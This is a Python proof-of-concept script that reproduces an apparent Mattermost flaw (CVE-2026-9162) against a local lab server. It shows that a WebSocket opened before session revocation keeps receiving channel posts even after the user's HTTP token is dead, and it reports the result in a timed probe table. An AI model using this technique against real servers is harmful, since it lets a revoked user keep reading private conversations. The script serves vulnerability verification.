#!/usr/bin/env python3
"""Reproduce CVE-2026-9162 against a local Mattermost lab.

Mattermost <= 10.11.17 fails to invalidate cached auth on ACTIVE WebSocket connections
during global session revocation (fixed in 10.11.18). This script demonstrates that: after
revocation, rahul's HTTP token is dead (401) but his already-open WebSocket keeps receiving
posts on the vulnerable version.

Standalone: uses only httpx + websockets. Does NOT import revobench. Never prints tokens
or passwords. All timing uses perf_counter_ns (client side).

API paths verified against the Mattermost v4 OpenAPI source (mattermost-api-reference):
  POST /api/v4/users/login                          (token in the "Token" response header)
  POST /api/v4/users/sessions/revoke/all            (RevokeSessionsFromAllUsers, --trigger global)
  POST /api/v4/users/{user_id}/sessions/revoke/all  (RevokeAllSessions,          --trigger user)
  GET  /api/v4/users/me                             (401 when the token is dead)

Run:
  python repro.py --trigger global
  python repro.py --trigger user
"""

import argparse
import asyncio
import json
import os
import secrets
import sys
import time

import httpx
from websockets.asyncio.client import connect
from websockets.exceptions import ConnectionClosed

BASE_URL = "http://localhost:8065"
WS_URL = "ws://localhost:8065/api/v4/websocket"
TEAM = "lab"
CHANNEL = "project-x"
PROBES = 18            # every 10 s for 180 s
INTERVAL_S = 10
NS = 1_000_000_000


def password_for(user: str) -> str:
    var = "REVOBENCH_PW_" + user.upper()
    value = os.environ.get(var)
    if not value:
        sys.exit(f"Set {var} to the test password you used in setup.ps1.")
    return value


def now() -> int:
    return time.perf_counter_ns()


def auth(token: str) -> dict:
    return {"Authorization": f"Bearer {token}"}


class Socket:
    """One Mattermost WebSocket, with a background reader recording the posts it sees."""

    def __init__(self, name: str) -> None:
        self.name = name
        self.ws = None
        self.seen: dict[str, int] = {}   # message body -> receive time (ns)
        self.closed = False
        self.close_code: int | None = None
        self.closed_at: int | None = None
        self._task: asyncio.Task | None = None

    async def open_and_auth(self, token: str) -> None:
        self.ws = await connect(WS_URL, max_size=None, open_timeout=10)
        await self.ws.send(json.dumps(
            {"seq": 1, "action": "authentication_challenge", "data": {"token": token}}
        ))
        self._task = asyncio.create_task(self._read())

    async def _read(self) -> None:
        try:
            async for raw in self.ws:
                try:
                    msg = json.loads(raw)
                except ValueError:
                    continue
                if msg.get("event") == "posted":
                    try:
                        post = json.loads(msg["data"]["post"])
                    except (KeyError, TypeError, ValueError):
                        continue
                    body = post.get("message", "")
                    if body:
                        self.seen[body] = now()
        except ConnectionClosed as e:
            self.close_code = e.rcvd.code if e.rcvd else None
        except Exception:
            pass
        finally:
            self.closed = True
            self.closed_at = now()

    async def close(self) -> None:
        if self._task:
            self._task.cancel()
        if self.ws:
            try:
                await self.ws.close()
            except Exception:
                pass


async def login(client: httpx.AsyncClient, username: str) -> tuple[str, str]:
    r = await client.post("/api/v4/users/login",
                          json={"login_id": username, "password": password_for(username)})
    r.raise_for_status()
    return r.headers["Token"], r.json()["id"]  # token stays local; never printed


async def channel_id(client: httpx.AsyncClient, token: str) -> str:
    r = await client.get(f"/api/v4/teams/name/{TEAM}/channels/name/{CHANNEL}", headers=auth(token))
    r.raise_for_status()
    return r.json()["id"]


async def post_message(client: httpx.AsyncClient, token: str, cid: str, body: str) -> None:
    r = await client.post("/api/v4/posts", json={"channel_id": cid, "message": body},
                          headers=auth(token))
    r.raise_for_status()


async def wait_seen(sock: Socket, body: str, timeout_s: float) -> bool:
    deadline = now() + int(timeout_s * NS)
    while now() < deadline:
        if body in sock.seen:
            return True
        await asyncio.sleep(0.1)
    return False


async def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--trigger", choices=["global", "user"], required=True,
                    help="global = revoke all users' sessions; user = revoke rahul's only")
    args = ap.parse_args()

    async with httpx.AsyncClient(base_url=BASE_URL, timeout=15, trust_env=False) as client:
        # 1. log everyone in
        rahul_token, rahul_id = await login(client, "rahul")
        anita_token, _ = await login(client, "anita")
        admin_token, _ = await login(client, "admin1")
        cid = await channel_id(client, admin_token)

        # 2. open sockets BEFORE revocation
        rahul_old = Socket("rahul_old")
        anita_old = Socket("anita_old")
        await rahul_old.open_and_auth(rahul_token)
        await anita_old.open_and_auth(anita_token)
        await asyncio.sleep(1)  # let the hello/auth handshake settle

        # 3. pre-probe: both sockets must receive a normal post
        pre = f"pre:{secrets.token_hex(6)}"
        await post_message(client, admin_token, cid, pre)
        r_pre = await wait_seen(rahul_old, pre, 10)
        a_pre = await wait_seen(anita_old, pre, 10)
        print(f"pre-probe received  rahul_old={r_pre}  anita_old={a_pre}")
        if not (r_pre and a_pre):
            await rahul_old.close()
            await anita_old.close()
            sys.exit("pre-probe failed (channel membership / setup problem). Not proceeding.")

        # 4. TRIGGER the revocation; record t_ack = when the response arrives
        if args.trigger == "global":
            used = "POST /api/v4/users/sessions/revoke/all (RevokeSessionsFromAllUsers)"
            resp = await client.post("/api/v4/users/sessions/revoke/all", headers=auth(admin_token))
        else:
            used = f"POST /api/v4/users/{rahul_id}/sessions/revoke/all (RevokeAllSessions)"
            resp = await client.post(f"/api/v4/users/{rahul_id}/sessions/revoke/all",
                                     headers=auth(admin_token))
        t_ack = now()
        print(f"trigger endpoint used: {used} -> HTTP {resp.status_code}")

        # 5. rahul's OLD token must now be dead over HTTP
        me = await client.get("/api/v4/users/me", headers=auth(rahul_token))
        verdict = "OK (dead)" if me.status_code == 401 else "UNEXPECTED (still valid)"
        print(f"rahul old token  GET /api/v4/users/me -> HTTP {me.status_code}  expect 401  {verdict}")

        # 6. admin1 and anita log in AGAIN (a global revoke kills admin's own session too).
        #    anita opens a NEW socket; rahul keeps his OLD socket and does NOT reconnect.
        admin_token, _ = await login(client, "admin1")
        anita_token, _ = await login(client, "anita")
        await anita_old.close()
        anita_new = Socket("anita_new")
        await anita_new.open_and_auth(anita_token)
        await asyncio.sleep(1)

        # 7. probe train: every 10 s for 180 s
        rows = []
        for k in range(PROBES):
            target = t_ack + k * INTERVAL_S * NS
            delay = (target - now()) / NS
            if delay > 0:
                await asyncio.sleep(delay)
            body = f"probe:{k}:{secrets.token_hex(6)}"
            rahul_open = not rahul_old.closed
            try:
                await post_message(client, admin_token, cid, body)
                posted = True
            except httpx.HTTPError:
                posted = False
            rows.append((k, (now() - t_ack) / NS, body, rahul_open, posted))

        await asyncio.sleep(INTERVAL_S)  # let the final probe arrive

        # 8. results table
        print()
        print(f"{'k':>2}  {'t+s':>6}  {'anita_got':>9}  {'rahul_got':>9}  {'rahul_socket_open':>17}")
        print("-" * 56)
        leaked = 0
        for k, secs, body, rahul_open, posted in rows:
            anita_got = body in anita_new.seen
            rahul_got = body in rahul_old.seen
            leaked += rahul_got
            note = "" if posted else "  (admin post failed)"
            print(f"{k:>2}  {secs:>6.1f}  {str(anita_got):>9}  {str(rahul_got):>9}  "
                  f"{str(rahul_open):>17}{note}")

        print()
        if rahul_old.closed and rahul_old.closed_at is not None:
            print(f"rahul OLD socket closed at t+{(rahul_old.closed_at - t_ack) / NS:.1f}s "
                  f"(close code {rahul_old.close_code})")
        else:
            print("rahul OLD socket was still open at the end")
        print(f"probes delivered to rahul's OLD (revoked) socket: {leaked}/{PROBES}")
        # A post reaching the revoked socket is a factual leak. "Then stopped" still counts:
        # the point it stopped is a real enforcement interval, not a non-result.
        print(f"=> leak reproduced on this version/trigger: {leaked} post(s) reached the revoked socket"
              if leaked else "=> no leak with this trigger on this version (try --trigger user before concluding)")

        await rahul_old.close()
        await anita_new.close()
    return 0


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
